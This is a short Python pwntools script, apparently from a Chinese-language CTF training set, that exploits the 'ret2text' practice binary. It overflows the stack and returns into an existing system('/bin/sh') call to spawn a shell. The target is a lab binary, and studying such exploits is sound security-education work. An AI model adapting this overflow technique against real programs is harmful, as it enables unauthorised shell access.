#!/usr/bin/env python3
"""案例 1 ret2text：程序内有现成的 system("/bin/sh") 代码。
secure() 里先取随机数再比较输入，因此不进入判断，直接跳到
mov dword ptr [esp], "/bin/sh" ; call system 这两条指令。"""
import common
from pwn import log, p32


def run():
    elf = common.load("ret2text")
    binsh = next(elf.search(b"/bin/sh"))
    secure = elf.symbols["secure"]
    code = elf.read(secure, 0x100)
    # c7 04 24 <imm32> 就是 mov dword ptr [esp], imm32
    target = secure + code.index(b"\xc7\x04\x24" + p32(binsh))
    log.info("secure = %#x，其中 mov [esp], %#x 的指令在 %#x",
             secure, binsh, target)

    payload = b"A" * common.RET_OFFSET + p32(target)
    log.info("payload %d 字节：0x6c+4 字节填充 + 返回地址", len(payload))

    io = common.spawn("ret2text")
    io.sendlineafter(b"do you know anything?", payload)
    common.pwned(io, "ret2text")


if __name__ == "__main__":
    common.run(run)
